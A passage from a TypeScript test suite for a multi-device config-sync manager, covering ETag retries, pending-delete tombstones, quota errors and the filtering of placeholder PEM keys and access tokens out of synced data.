    expect((await manager.sync()).status).toBe('ok')

    const initialState = JSON.parse(await readFile(join(dir, 'state.json'), 'utf8')) as {
      items: Record<string, { etag: string | null; record: { baseChecksum: string | null } }>
    }
    const initialEtag = initialState.items['commands-roles\0command:ship']?.etag
    const initialBaseChecksum =
      initialState.items['commands-roles\0command:ship']?.record.baseChecksum

    adapter.commandsRoles.set('command:ship', {
      id: 'ship',
      kind: 'command',
      name: 'ship',
      content: 'v2-local',
    })
    remainingForced412 = 4

    const exhaustedRes = await manager.sync()
    expect(remainingForced412).toBe(0)
    expect(exhaustedRes.status).toBe('error')
    expect(exhaustedRes.pushed).toBe(0)

    const stateAfterExhaust = JSON.parse(await readFile(join(dir, 'state.json'), 'utf8')) as {
      items: Record<
        string,
        {
          etag: string | null
          pendingUpload?: boolean
          record: { baseChecksum: string | null }
        }
      >
    }
    const persistedItem = stateAfterExhaust.items['commands-roles\0command:ship']
    expect(persistedItem?.etag).toBe(initialEtag)
    expect(persistedItem?.pendingUpload).toBe(true)
    expect(persistedItem?.record.baseChecksum).toBe(initialBaseChecksum)

    // Next sync succeeds cleanly and pushes v2-local.
    const retryRes = await manager.sync()
    expect(retryRes.status).toBe('ok')
    expect(retryRes.pushed).toBe(1)
  })

  it('syncs plugins with non-sensitive setting keys, skips only PEM-containing free-text items without tombstoning, and respects enabledDomains (#7542)', async () => {
    const dirA = await makeTempDir('kettu-sync-7542-a-')
    const dirB = await makeTempDir('kettu-sync-7542-b-')
    const vault = new FakeSyncVaultServer('kettu-cloud')
    const keyStoreA = new InMemorySyncKeyStore()
    const keyStoreB = new InMemorySyncKeyStore()
    const adapterA = new InMemoryHostAdapter()
    const adapterB = new InMemoryHostAdapter()
    const warningsA: string[] = []
    let clock = 1_705_000_000_000

    adapterA.settings = { appearance: { theme: 'dark' } }
    adapterA.plugins.set('kettu:acme/cli-helper', {
      id: 'p112233445566',
      source: { kind: 'kettu', id: 'acme/cli-helper' },
      development: false,
      enabled: true,
      installedAt: 1000,
      updatedAt: 2000,
      revision: '1.0.0',
      origin: '@acme/cli-helper',
      contents: {
        name: 'cli-helper',
        title: 'CLI Helper',
        description: 'Plugin with common non-sensitive setting keys',
        version: '1.0.0',
        author: 'Acme',
        homepage: null,
        repository: null,
        license: 'MIT',
        titles: {},
        descriptions: {},
        kettu: null,
        icon: null,
        skills: [],
        servers: [],
        commands: [],
        roles: [],
        workflows: [],
        themes: [],
        templates: [],
        script: null,
        permissions: [],
        events: [],
        settings: [],
        tools: [],
        views: [],
        mentions: [],
        links: [],
        hooks: false,
        warnings: [],
      },
      kept: { skills: [], servers: [], workflows: [] },
      previous: null,
      held: null,
      updateError: null,
      values: {
        binaryPath: '/opt/acme/bin/helper',
        shellPath: '/bin/zsh',
        configDir: '.acme-helper',
        memory: true,
        sessions: '12',
        threads: '4',
        accessToken: 'must-be-stripped-token',
      },
      secretsSet: [],
    })
    adapterA.memories.set('global:ssh-prose', {
      kind: 'memory',
      layer: 'global',
      id: 'ssh-prose',
      title: 'SSH prose guide',
      description: 'Inline PEM reference',
      body: 'Confirm keys start with `-----BEGIN RSA PRIVATE KEY-----` when debugging.',
      source: { agentId: null, sessionId: null },
      updatedAt: 1_705_000_000_001,
    })
    adapterA.memories.set('global:ssh-pem-block', {
      kind: 'memory',
      layer: 'global',
      id: 'ssh-pem-block',
      title: 'Example PEM block',
      description: 'Should skip without blocking other domains',
      body: 'Example:\n-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEA0123456789abcdef0123456789abcdef\n-----END RSA PRIVATE KEY-----',
      source: { agentId: null, sessionId: null },
      updatedAt: 1_705_000_000_002,
    })
    adapterA.commandsRoles.set('command:clean-cmd', {
      id: 'clean-cmd',
      kind: 'command',
      name: 'clean-cmd',
      content: 'Run tests cleanly.',
    })
    adapterA.commandsRoles.set('command:pem-cmd', {
      id: 'pem-cmd',
      kind: 'command',
      name: 'pem-cmd',
      content: '-----BEGIN OPENSSH PRIVATE KEY-----\nsecret-material',
    })

    const activeDomains: ConfigSyncDomain[] = ['settings', 'plugins', 'memory', 'commands-roles']
    const managerA = new ConfigSyncManager({
      accountId: 'acc-7542',
      deviceId: 'dev-a',
      dataDir: dirA,
      keyStore: keyStoreA,
      backend: vault,
      adapter: adapterA,
      enabledDomains: activeDomains,
      requireExecutableGate: false,
      now: () => (clock += 100),
      log: { warn: (msg) => warningsA.push(msg) },
    })
    const managerB = new ConfigSyncManager({
      accountId: 'acc-7542',
      deviceId: 'dev-b',
      dataDir: dirB,
      keyStore: keyStoreB,
      backend: vault,
      adapter: adapterB,
      enabledDomains: activeDomains,
      requireExecutableGate: false,
      now: () => (clock += 100),
    })

    const { recoveryCode } = await managerA.initializeNewKey()
    await managerB.importRecoveryCode(recoveryCode)

    const pushA = await managerA.sync()
    expect(pushA.status).toBe('ok')
    expect(warningsA.some((w) => w.includes('global:ssh-pem-block'))).toBe(true)
    expect(warningsA.some((w) => w.includes('command:pem-cmd'))).toBe(true)

    const pullB = await managerB.sync()
    expect(pullB.status).toBe('ok')
    expect((adapterB.settings.appearance as Record<string, unknown>)?.theme).toBe('dark')
    expect(adapterB.plugins.get('kettu:acme/cli-helper')?.values).toEqual({
      binaryPath: '/opt/acme/bin/helper',
      shellPath: '/bin/zsh',
      configDir: '.acme-helper',
      memory: true,
      sessions: '12',
      threads: '4',
    })
    expect(adapterB.memories.get('global:ssh-prose')?.body).toContain(
      '-----BEGIN RSA PRIVATE KEY-----',
    )
    expect(adapterB.memories.has('global:ssh-pem-block')).toBe(false)
    expect(adapterB.commandsRoles.has('command:clean-cmd')).toBe(true)
    expect(adapterB.commandsRoles.has('command:pem-cmd')).toBe(false)

    // Editing a previously-synced memory to contain a PEM block skips it without emitting a DELETE tombstone.
    adapterA.memories.set('global:ssh-prose', {
      kind: 'memory',
      layer: 'global',
      id: 'ssh-prose',
      title: 'SSH prose guide',
      description: 'Edited with PEM block',
      body: '-----BEGIN RSA PRIVATE KEY-----\nlocal-only-secret',
      source: { agentId: null, sessionId: null },
      updatedAt: 1_705_000_000_999,
    })
    const editSyncA = await managerA.sync()
    expect(editSyncA.status).toBe('ok')
    expect(editSyncA.deleted).toBe(0)
    const pullBAfterSkip = await managerB.sync()
    expect(pullBAfterSkip.status).toBe('ok')
    expect(adapterB.memories.has('global:ssh-prose')).toBe(true)

    // Disabling a broken domain isolates it so remaining enabled domains keep syncing.
    adapterA.secretsVault = {
      sshSecrets: {
        bad: {
          privateKey: 'ok',
          hostIdentityKey: 'forbidden-ed25519-private',
        } as unknown as { privateKey: string },
      },
    }
    const disabledSecretsSync = await managerA.sync()
    expect(disabledSecretsSync.status).toBe('ok')

    // Re-enabling secrets triggers the vault guard; turning it back off recovers other domains immediately.
    managerA.updateDomainConfig([...activeDomains, 'secrets'], {
      botPersonas: false,
      routines: false,
      sshBookmarks: false,
      modelProviders: false,
    })
    const enabledSecretsSync = await managerA.sync()
    expect(enabledSecretsSync.status).toBe('error')
    expect(enabledSecretsSync.error).toContain('forbidden identity key')

    managerA.updateDomainConfig(activeDomains, {
      botPersonas: false,
      routines: false,
      sshBookmarks: false,
      modelProviders: false,
    })
    ;(adapterA.settings.appearance as Record<string, unknown>).theme = 'light'
    const recoveredSync = await managerA.sync()
    expect(recoveredSync.status).toBe('ok')
    expect(recoveredSync.pushed).toBeGreaterThanOrEqual(1)
  })

  it('tracks pendingDeleteApply, holds cursor, prevents resurrection across restarts, and retries local delete on recovery (#7775)', async () => {
    const dirA = await makeTempDir('kettu-sync-7775-del-a-')
    const dirB = await makeTempDir('kettu-sync-7775-del-b-')
    const vault = new FakeSyncVaultServer('kettu-cloud', { strictItemIdValidation: true })
    const keyStoreA = new InMemorySyncKeyStore()
    const keyStoreB = new InMemorySyncKeyStore()
    let clock = 1_706_000_000_000

    const adapterA = new InMemoryHostAdapter()
    adapterA.commandsRoles.set('command:keep-alive', {
      id: 'keep-alive',
      kind: 'command',
      name: 'keep-alive',
      content: 'Unchanged command',
    })
    adapterA.commandsRoles.set('command:locked-del', {
      id: 'locked-del',
      kind: 'command',
      name: 'locked-del',
      content: 'Will fail to delete locally on Device B',
    })
    adapterA.commandsRoles.set('command:clean-del', {
      id: 'clean-del',
      kind: 'command',
      name: 'clean-del',
      content: 'Will delete cleanly on Device B',
    })
    const adapterB = new InMemoryHostAdapter()

    const putCallsB: Array<{ domain: ConfigSyncDomain; itemId: string }> = []
    const instrumentedBackendB: SyncStorageBackend = {
      id: vault.id,
      status: () => vault.status(),
      list: (params) => vault.list(params),
      get: (domain, itemId) => vault.get(domain, itemId),
      put: async (params) => {
        putCallsB.push({ domain: params.domain, itemId: params.itemId })
        return vault.put(params)
      },
      delete: (params) => vault.delete(params),
      reset: () => vault.reset(),
    }

    let failLockedDelete = false
    const flakyAdapterB: LocalSyncAdapter = {
      readLocalInput: () => adapterB.readLocalInput(),
      restoreBackupState: (s) => adapterB.restoreBackupState(s),
      applyRemoteChanges: async (batch) => {
        const normalDeletes = failLockedDelete
          ? batch.deletes.filter((d) => d.itemId !== 'command:locked-del')
          : batch.deletes
        const failedDeletes = failLockedDelete
          ? batch.deletes.filter((d) => d.itemId === 'command:locked-del')
          : []
        await adapterB.applyRemoteChanges({
          settings: batch.settings,
          upserts: batch.upserts,
          deletes: normalDeletes,
        })
        return {
          deletes: [
            ...normalDeletes.map((d) => ({
              domain: d.domain,
              itemId: d.itemId,
              status: 'applied' as const,
            })),
            ...failedDeletes.map((d) => ({
              domain: d.domain,
              itemId: d.itemId,
              status: 'failed' as const,
              reason: 'EBUSY: file locked',
            })),
          ],
        }
      },
    }

    const makeManagerB = () =>
      new ConfigSyncManager({
        accountId: 'acc-7775',
        deviceId: 'dev-b',
        dataDir: dirB,
        keyStore: keyStoreB,
        backend: instrumentedBackendB,
        adapter: flakyAdapterB,
        enabledDomains: ['commands-roles'],
        requireExecutableGate: false,
        now: () => (clock += 100),
      })

    const managerA = new ConfigSyncManager({
      accountId: 'acc-7775',
      deviceId: 'dev-a',
      dataDir: dirA,
      keyStore: keyStoreA,
      backend: vault,
      adapter: adapterA,
      enabledDomains: ['commands-roles'],
      requireExecutableGate: false,
      now: () => (clock += 100),
    })
    const managerB = makeManagerB()

    const { recoveryCode } = await managerA.initializeNewKey()
    await managerB.importRecoveryCode(recoveryCode)

    expect((await managerA.sync()).status).toBe('ok')
    expect((await managerB.sync()).status).toBe('ok')
    expect(adapterB.commandsRoles.has('command:locked-del')).toBe(true)
    expect(adapterB.commandsRoles.has('command:clean-del')).toBe(true)
    const baselineCursor = (await managerB.getStatus()).cursor

    // Device A deletes both commands and pushes tombstones.
    adapterA.commandsRoles.delete('command:locked-del')
    adapterA.commandsRoles.delete('command:clean-del')
    const deleteSyncA = await managerA.sync()
    expect(deleteSyncA.status).toBe('ok')
    expect(deleteSyncA.deleted).toBe(2)

    // 1. Device B pulls both tombstones while deleting `locked-del` fails locally.
    failLockedDelete = true
    putCallsB.length = 0
    const failDelRes = await managerB.sync()
    expect(failDelRes.status).toBe('ok')
    expect(failDelRes.pushed).toBe(0)
    expect(putCallsB).toEqual([])
    expect(adapterB.commandsRoles.has('command:clean-del')).toBe(false)
    expect(adapterB.commandsRoles.has('command:locked-del')).toBe(true)
    // Cursor must not advance past the unapplied delete tombstone.
    expect((await managerB.getStatus()).cursor).toBe(baselineCursor)

    const persistedAfterFail = JSON.parse(await readFile(join(dirB, 'state.json'), 'utf8')) as {
      cursor: number
      items: Record<
        string,
        {
          pendingDeleteApply?: string
          pendingDeleteApplyReason?: string
          record: { deleted: boolean; lamport: number }
        }
      >
    }
    const lockedKey = `commands-roles\0command:locked-del`
    expect(persistedAfterFail.cursor).toBe(baselineCursor)
    expect(persistedAfterFail.items[lockedKey]?.record.deleted).toBe(true)
    expect(persistedAfterFail.items[lockedKey]?.pendingDeleteApply).toBe('failed')
    expect(persistedAfterFail.items[lockedKey]?.pendingDeleteApplyReason).toBe('EBUSY: file locked')
    const lamportAfterFirstFail = persistedAfterFail.items[lockedKey]!.record.lamport

    // 2. Even after a restart and >90 days (beyond tombstone TTL), Device B must NOT resurrect
    //    `locked-del` or overwrite the remote tombstone, and must keep legitimate local recreations
    //    of `clean-del` intact while cursor is held back.
    clock += 100 * 24 * 60 * 60 * 1000
    adapterB.commandsRoles.set('command:clean-del', {
      id: 'clean-del',
      kind: 'command',
      name: 'clean-del',
      content: 'Recreated locally on Device B',
    })
    const restartedB = makeManagerB()
    const stillFailedRes = await restartedB.sync()
    expect(stillFailedRes.status).toBe('ok')
    expect((await restartedB.getStatus()).cursor).toBe(baselineCursor)
    expect(adapterB.commandsRoles.has('command:locked-del')).toBe(true)
    // Only the recreated `clean-del` may be pushed; `locked-del` must NEVER be pushed.
    expect(putCallsB.some((c) => c.itemId === encodeSyncItemId('command:locked-del'))).toBe(false)
    expect(putCallsB.some((c) => c.itemId === encodeSyncItemId('command:clean-del'))).toBe(true)
    expect(adapterB.commandsRoles.get('command:clean-del')?.content).toBe(
      'Recreated locally on Device B',
    )
    const remoteLockedStillDeleted = await vault.get(
      'commands-roles',
      encodeSyncItemId('command:locked-del'),
    )
    expect(remoteLockedStillDeleted?.deleted).toBe(true)

    // Verify retry did not inflate the pending delete tombstone's Lamport clock.
    const persistedAfterSecondFail = JSON.parse(
      await readFile(join(dirB, 'state.json'), 'utf8'),
    ) as {
      items: Record<string, { record: { lamport: number } }>
    }
    expect(persistedAfterSecondFail.items[lockedKey]?.record.lamport).toBe(lamportAfterFirstFail)

    // Device A syncing sees zero resurrection of `locked-del`, and receives recreated `clean-del`.
    expect((await managerA.sync()).status).toBe('ok')
    expect(adapterA.commandsRoles.has('command:locked-del')).toBe(false)
    expect(adapterA.commandsRoles.get('command:clean-del')?.content).toBe(
      'Recreated locally on Device B',
    )

    // 3. Once the local lock clears, Device B applies the pending delete, clears pendingDeleteApply,
    //    and advances cursor cleanly.
    failLockedDelete = false
    putCallsB.length = 0
    const recoveredRes = await restartedB.sync()
    expect(recoveredRes.status).toBe('ok')
    expect(recoveredRes.pushed).toBe(0)
    expect(putCallsB).toEqual([])
    expect(adapterB.commandsRoles.has('command:locked-del')).toBe(false)
    expect((await restartedB.getStatus()).cursor).toBeGreaterThan(baselineCursor)

    const persistedAfterRecover = JSON.parse(await readFile(join(dirB, 'state.json'), 'utf8')) as {
      items: Record<
        string,
        {
          pendingDeleteApply?: string
          pendingDeleteApplyReason?: string
          record: { deleted: boolean }
        }
      >
    }
    expect(persistedAfterRecover.items[lockedKey]?.record.deleted).toBe(true)
    expect(persistedAfterRecover.items[lockedKey]?.pendingDeleteApply).toBeUndefined()
    expect(persistedAfterRecover.items[lockedKey]?.pendingDeleteApplyReason).toBeUndefined()

    // Final idempotent sync on both devices confirms full convergence with zero uploads.
    expect((await restartedB.sync()).pushed).toBe(0)
    expect((await managerA.sync()).pushed).toBe(0)
    expect(adapterA.commandsRoles.has('command:locked-del')).toBe(false)
    expect(adapterB.commandsRoles.has('command:locked-del')).toBe(false)
  })

  it('tracks deferred delete outcomes without blocking cursor and retries conflict-resolved deletes (#7775)', async () => {
    const dirA = await makeTempDir('kettu-sync-7775-defer-a-')
    const dirB = await makeTempDir('kettu-sync-7775-defer-b-')
    const vault = new FakeSyncVaultServer('kettu-cloud', { strictItemIdValidation: true })
    const keyStoreA = new InMemorySyncKeyStore()
    const keyStoreB = new InMemorySyncKeyStore()
    let clock = 1_706_100_000_000

    const adapterA = new InMemoryHostAdapter()
    adapterA.commandsRoles.set('command:deferred-del', {
      id: 'deferred-del',
      kind: 'command',
      name: 'deferred-del',
      content: 'v1',
    })
    adapterA.commandsRoles.set('command:conflict-del', {
      id: 'conflict-del',
      kind: 'command',
      name: 'conflict-del',
      content: 'v1',
    })
    const adapterB = new InMemoryHostAdapter()

    let deferDelete = false
    let failConflictDelete = false
    const customAdapterB: LocalSyncAdapter = {
      readLocalInput: () => adapterB.readLocalInput(),
      restoreBackupState: (s) => adapterB.restoreBackupState(s),
      applyRemoteChanges: async (batch) => {
        const appliedDeletes: SyncApplyBatch['deletes'] = []
        const extraOutcomes: Array<{
          domain: Exclude<ConfigSyncDomain, 'settings'>
          itemId: string
          status: 'deferred' | 'failed'
          reason: string
        }> = []
        for (const d of batch.deletes) {
          if (deferDelete && d.itemId === 'command:deferred-del') {
            extraOutcomes.push({
              domain: d.domain,
              itemId: d.itemId,
              status: 'deferred',
              reason: 'unmapped_project',
            })
          } else if (failConflictDelete && d.itemId === 'command:conflict-del') {
            extraOutcomes.push({
              domain: d.domain,
              itemId: d.itemId,
              status: 'failed',
              reason: 'EPERM conflict delete',
            })
          } else {
            appliedDeletes.push(d)
          }
        }
        await adapterB.applyRemoteChanges({
          settings: batch.settings,
          upserts: batch.upserts,
          deletes: appliedDeletes,
        })
        return {
          deletes: [
            ...appliedDeletes.map((d) => ({
              domain: d.domain,
              itemId: d.itemId,
              status: 'applied' as const,
            })),
            ...extraOutcomes,
          ],
        }
      },
    }

    const managerA = new ConfigSyncManager({
      accountId: 'acc-7775-defer',
      deviceId: 'dev-a',
      dataDir: dirA,
      keyStore: keyStoreA,
      backend: vault,
      adapter: adapterA,
      enabledDomains: ['commands-roles'],
      requireExecutableGate: false,
      now: () => (clock += 100),
    })
    const managerB = new ConfigSyncManager({
      accountId: 'acc-7775-defer',
      deviceId: 'dev-b',
      dataDir: dirB,
      keyStore: keyStoreB,
      backend: vault,
      adapter: customAdapterB,
      enabledDomains: ['commands-roles'],
      requireExecutableGate: false,
      now: () => (clock += 100),
    })

    const { recoveryCode } = await managerA.initializeNewKey()
    await managerB.importRecoveryCode(recoveryCode)

    expect((await managerA.sync()).status).toBe('ok')
    expect((await managerB.sync()).status).toBe('ok')
    const cursorBeforeDelete = (await managerB.getStatus()).cursor

    // 1. Deferred delete records pendingDeleteApply='deferred', advances cursor, never resurrects,
    //    and executes via pendingRetryDeletes once the defer condition clears.
    adapterA.commandsRoles.delete('command:deferred-del')
    expect((await managerA.sync()).deleted).toBe(1)

    deferDelete = true
    expect((await managerB.sync()).status).toBe('ok')
    expect((await managerB.getStatus()).cursor).toBeGreaterThan(cursorBeforeDelete)
    expect(adapterB.commandsRoles.has('command:deferred-del')).toBe(true)

    // Subsequent sync while still deferred must not upload or resurrect.
    const secondDeferRes = await managerB.sync()
    expect(secondDeferRes.pushed).toBe(0)
    expect(
      (await vault.get('commands-roles', encodeSyncItemId('command:deferred-del')))?.deleted,
    ).toBe(true)

    // Once un-deferred, pendingRetryDeletes removes the local copy without any new remote pull.
    deferDelete = false
    const clearDeferRes = await managerB.sync()
    expect(clearDeferRes.status).toBe('ok')
    expect(clearDeferRes.pushed).toBe(0)
    expect(adapterB.commandsRoles.has('command:deferred-del')).toBe(false)

    // 2. Conflict resolved in favor of remote deletion whose local delete fails records
    //    pendingDeleteApply='failed' and retries cleanly on the next sync without resurrecting.
    adapterA.commandsRoles.delete('command:conflict-del')
    adapterB.commandsRoles.set('command:conflict-del', {
      id: 'conflict-del',
      kind: 'command',
      name: 'conflict-del',
      content: 'local concurrent edit',
    })
    expect((await managerA.sync()).deleted).toBe(1)
    const conflictRes = await managerB.sync()
    expect(conflictRes.conflicts).toHaveLength(1)

    failConflictDelete = true
    await managerB.resolveConflict(conflictRes.conflicts[0]!.id, 'remote')
    expect(adapterB.commandsRoles.has('command:conflict-del')).toBe(true)

    // Next sync while still failing does not resurrect the deleted item.
    const stillFailingConflictSync = await managerB.sync()
    expect(stillFailingConflictSync.pushed).toBe(0)
    expect(
      (await vault.get('commands-roles', encodeSyncItemId('command:conflict-del')))?.deleted,
    ).toBe(true)

    // Once local delete recovers, pendingRetryDeletes finishes deleting it.
    failConflictDelete = false
    const recoveredConflictSync = await managerB.sync()
    expect(recoveredConflictSync.pushed).toBe(0)
    expect(adapterB.commandsRoles.has('command:conflict-del')).toBe(false)
  })

  it('surfaces quota_exceeded on settings group push, updates usage/quota, keeps pendingUpload, and retries after recovery (#7673)', async () => {
    const dirA = await makeTempDir('kettu-sync-7673-settings-a-')
    const dirB = await makeTempDir('kettu-sync-7673-settings-b-')
    const vault = new FakeSyncVaultServer('kettu-cloud', { strictItemIdValidation: true })
    const keyStoreA = new InMemorySyncKeyStore()
    const keyStoreB = new InMemorySyncKeyStore()
    let clock = 1_706_200_000_000

    const adapterA = new InMemoryHostAdapter()
    adapterA.settings = { appearance: { theme: 'default-dark' } }
    const adapterB = new InMemoryHostAdapter()
    adapterB.settings = { appearance: { theme: 'default-light' } }

    let quotaRejectSettings = false
    const backendA: SyncStorageBackend = {
      id: vault.id,
      status: () => vault.status(),
      list: (params) => vault.list(params),
      get: (domain, itemId) => vault.get(domain, itemId),
      put: async (params) => {
        if (quotaRejectSettings && params.domain === 'settings') {
          return {
            ok: false,
            reason: 'quota_exceeded',
            usedBytes: 20 * 1024 * 1024,
            quotaBytes: 20 * 1024 * 1024,
            message: 'Vault storage full',
          }
        }
        return vault.put(params)
      },
      delete: (params) => vault.delete(params),
      reset: () => vault.reset(),
    }

    const peerNotifications: SyncPeerChangeNotification[] = []
    const peerNotifier: SyncPeerNotifier = {
      notify: async (notification) => {
        peerNotifications.push(notification)
      },
      subscribe: () => () => {},
    }

    const makeManagerA = () =>
      new ConfigSyncManager({
        accountId: 'acc-7673-settings',
        deviceId: 'dev-a',
        dataDir: dirA,
        keyStore: keyStoreA,
        backend: backendA,
        adapter: adapterA,
        peerNotifier,
        enabledDomains: ['settings'],
        requireExecutableGate: false,
        now: () => (clock += 100),
      })

    const managerA = makeManagerA()
    const managerB = new ConfigSyncManager({
      accountId: 'acc-7673-settings',
      deviceId: 'dev-b',
      dataDir: dirB,
      keyStore: keyStoreB,
      backend: vault,
      adapter: adapterB,
      enabledDomains: ['settings'],
      requireExecutableGate: false,
      now: () => (clock += 100),
    })

    const { recoveryCode } = await managerA.initializeNewKey()
    await managerB.importRecoveryCode(recoveryCode)

    expect((await managerA.sync()).status).toBe('ok')
    expect((await managerB.sync()).status).toBe('ok')
    const baselineStatus = await managerA.getStatus()
    expect(baselineStatus.lastSyncAt).not.toBeNull()
    peerNotifications.length = 0

    // Local settings change hits 507 quota_exceeded: must fail loudly, update usage/quota,
    // keep pendingUpload=true, and NOT refresh lastSyncAt or broadcast peer changes.
    adapterA.settings = { appearance: { theme: 'midnight' } }
    quotaRejectSettings = true
    const failedRes = await managerA.sync()
    expect(failedRes.status).toBe('error')
    expect(failedRes.pushed).toBe(0)
    expect(failedRes.error).toContain('quota exceeded')
    expect(failedRes.error).toContain('settings/appearance')
    expect(failedRes.error).toContain('20.0 MB / 20.0 MB')
    expect(failedRes.error).toContain('Vault storage full')
    expect(peerNotifications).toHaveLength(0)

    const statusAfterFail = await managerA.getStatus()
    expect(statusAfterFail.state).toBe('error')
    expect(statusAfterFail.error).toBe(failedRes.error)
    expect(statusAfterFail.usedBytes).toBe(20 * 1024 * 1024)
    expect(statusAfterFail.quotaBytes).toBe(20 * 1024 * 1024)
    expect(statusAfterFail.lastSyncAt).toBe(baselineStatus.lastSyncAt)

    const persistedAfterFail = JSON.parse(await readFile(join(dirA, 'state.json'), 'utf8')) as {
      lastSyncAt: number | null
      usedBytes: number | null
      quotaBytes: number | null
      settingsGroups: Record<string, { pendingUpload?: boolean }>
    }
    expect(persistedAfterFail.lastSyncAt).toBe(baselineStatus.lastSyncAt)
    expect(persistedAfterFail.usedBytes).toBe(20 * 1024 * 1024)
    expect(persistedAfterFail.quotaBytes).toBe(20 * 1024 * 1024)
    expect(persistedAfterFail.settingsGroups.appearance?.pendingUpload).toBe(true)

    // After restart and once quota clears, pendingUpload triggers automatic retry with no new edit.
    quotaRejectSettings = false
    const restartedA = makeManagerA()
    const recoveredRes = await restartedA.sync()
    expect(recoveredRes.status).toBe('ok')
    expect(recoveredRes.pushed).toBe(1)
    expect(recoveredRes.error).toBeUndefined()
    expect(peerNotifications).toHaveLength(1)

    const statusAfterRecover = await restartedA.getStatus()
    expect(statusAfterRecover.state).toBe('idle')
    expect(statusAfterRecover.error).toBeNull()
    expect(statusAfterRecover.lastSyncAt).toBeGreaterThan(baselineStatus.lastSyncAt!)

    const persistedAfterRecover = JSON.parse(await readFile(join(dirA, 'state.json'), 'utf8')) as {
      settingsGroups: Record<string, { pendingUpload?: boolean }>
    }
    expect(persistedAfterRecover.settingsGroups.appearance?.pendingUpload).toBeUndefined()

    expect((await managerB.sync()).status).toBe('ok')
    expect((adapterB.settings.appearance as Record<string, unknown>).theme).toBe('midnight')
  })

  it('surfaces quota_exceeded on collection item push (including after 412 retry), preserves pendingUpload, and lets unrelated items/deletes finish (#7673)', async () => {
    const dirA = await makeTempDir('kettu-sync-7673-items-a-')
    const dirB = await makeTempDir('kettu-sync-7673-items-b-')
    const vault = new FakeSyncVaultServer('kettu-cloud', { strictItemIdValidation: true })
    const keyStoreA = new InMemorySyncKeyStore()
    const keyStoreB = new InMemorySyncKeyStore()
    let clock = 1_706_300_000_000

    const adapterA = new InMemoryHostAdapter()
    adapterA.commandsRoles.set('command:big', {
      id: 'big',
      kind: 'command',
      name: 'big',
      content: 'v1',
    })
    adapterA.commandsRoles.set('command:small', {
      id: 'small',
      kind: 'command',
      name: 'small',
      content: 'small-v1',
    })
    adapterA.commandsRoles.set('command:delete-me', {
      id: 'delete-me',
      kind: 'command',
      name: 'delete-me',
      content: 'obsolete',
    })
    const adapterB = new InMemoryHostAdapter()

    const bigWireId = encodeSyncItemId('command:big')
    const smallWireId = encodeSyncItemId('command:small')
    const deleteWireId = encodeSyncItemId('command:delete-me')
    let quotaRejectBig = false
    let forceOneEtagRetryOnBig = false
    const backendA: SyncStorageBackend = {
      id: vault.id,
      status: () => vault.status(),
      list: (params) => vault.list(params),
      get: (domain, itemId) => vault.get(domain, itemId),
      put: async (params) => {
        if (params.domain === 'commands-roles' && params.itemId === bigWireId) {
          if (forceOneEtagRetryOnBig) {
            forceOneEtagRetryOnBig = false
            return { ok: false, reason: 'etag_mismatch', currentEtag: '"stale-etag"' }
          }
          if (quotaRejectBig) {
            return {
              ok: false,
              reason: 'quota_exceeded',
              usedBytes: 15 * 1024 * 1024,
              quotaBytes: 20 * 1024 * 1024,
              message: 'Payload exceeds 2 MB limit',
            }
          }
        }
        return vault.put(params)
      },
      delete: (params) => vault.delete(params),
      reset: () => vault.reset(),
    }

    const peerNotifications: SyncPeerChangeNotification[] = []
    const peerNotifier: SyncPeerNotifier = {
      notify: async (notification) => {
        peerNotifications.push(notification)
      },
      subscribe: () => () => {},
    }

    const managerA = new ConfigSyncManager({
      accountId: 'acc-7673-items',
      deviceId: 'dev-a',
      dataDir: dirA,
      keyStore: keyStoreA,
      backend: backendA,
      adapter: adapterA,
      peerNotifier,
      enabledDomains: ['commands-roles'],
      requireExecutableGate: false,
      now: () => (clock += 100),
    })
    const managerB = new ConfigSyncManager({
      accountId: 'acc-7673-items',
      deviceId: 'dev-b',
      dataDir: dirB,
      keyStore: keyStoreB,
      backend: vault,
      adapter: adapterB,
      enabledDomains: ['commands-roles'],
      requireExecutableGate: false,
      now: () => (clock += 100),
    })

    const { recoveryCode } = await managerA.initializeNewKey()
    await managerB.importRecoveryCode(recoveryCode)

    expect((await managerA.sync()).status).toBe('ok')
    expect((await managerB.sync()).status).toBe('ok')
    const baselineStatus = await managerA.getStatus()
    peerNotifications.length = 0

    // Edit big (will hit 412 retry then 413 quota_exceeded), edit small (succeeds), delete delete-me (succeeds).
    adapterA.commandsRoles.set('command:big', {
      id: 'big',
      kind: 'command',
      name: 'big',
      content: 'v2-oversized',
    })
    adapterA.commandsRoles.set('command:small', {
      id: 'small',
      kind: 'command',
      name: 'small',
      content: 'small-v2',
    })
    adapterA.commandsRoles.delete('command:delete-me')

    forceOneEtagRetryOnBig = true
    quotaRejectBig = true
    const partialRes = await managerA.sync()
    expect(partialRes.status).toBe('error')
    expect(partialRes.pushed).toBe(1)
    expect(partialRes.deleted).toBe(1)
    expect(partialRes.error).toContain('quota exceeded')
    expect(partialRes.error).toContain('commands-roles/command:big')
    expect(partialRes.error).toContain('15.0 MB / 20.0 MB')
    expect(partialRes.error).toContain('Payload exceeds 2 MB limit')

    // Peer notification must include only the confirmed push and delete, never the rejected big item.
    const notifiedIds = peerNotifications.flatMap((n) => n.changes.map((c) => c.itemId))
    expect(notifiedIds).toContain(smallWireId)
    expect(notifiedIds).toContain(deleteWireId)
    expect(notifiedIds).not.toContain(bigWireId)

    const statusAfterFail = await managerA.getStatus()
    expect(statusAfterFail.state).toBe('error')
    expect(statusAfterFail.error).toBe(partialRes.error)
    expect(statusAfterFail.quotaBytes).toBe(20 * 1024 * 1024)
    expect(statusAfterFail.lastSyncAt).toBe(baselineStatus.lastSyncAt)

    const persistedAfterFail = JSON.parse(await readFile(join(dirA, 'state.json'), 'utf8')) as {
      lastSyncAt: number | null
      items: Record<string, { pendingUpload?: boolean }>
    }
    expect(persistedAfterFail.lastSyncAt).toBe(baselineStatus.lastSyncAt)
    expect(persistedAfterFail.items['commands-roles\0command:big']?.pendingUpload).toBe(true)
    expect(persistedAfterFail.items['commands-roles\0command:small']?.pendingUpload).toBeUndefined()
    expect(
      persistedAfterFail.items['commands-roles\0command:delete-me']?.pendingUpload,
    ).toBeUndefined()

    // Once quota clears, next sync retries only command:big and clears error state.
    quotaRejectBig = false
    const recoveredRes = await managerA.sync()
    expect(recoveredRes.status).toBe('ok')
    expect(recoveredRes.pushed).toBe(1)
    expect(recoveredRes.deleted).toBe(0)

    const statusAfterRecover = await managerA.getStatus()
    expect(statusAfterRecover.state).toBe('idle')
    expect(statusAfterRecover.error).toBeNull()
    expect(statusAfterRecover.lastSyncAt).toBeGreaterThan(baselineStatus.lastSyncAt!)

    expect((await managerB.sync()).status).toBe('ok')
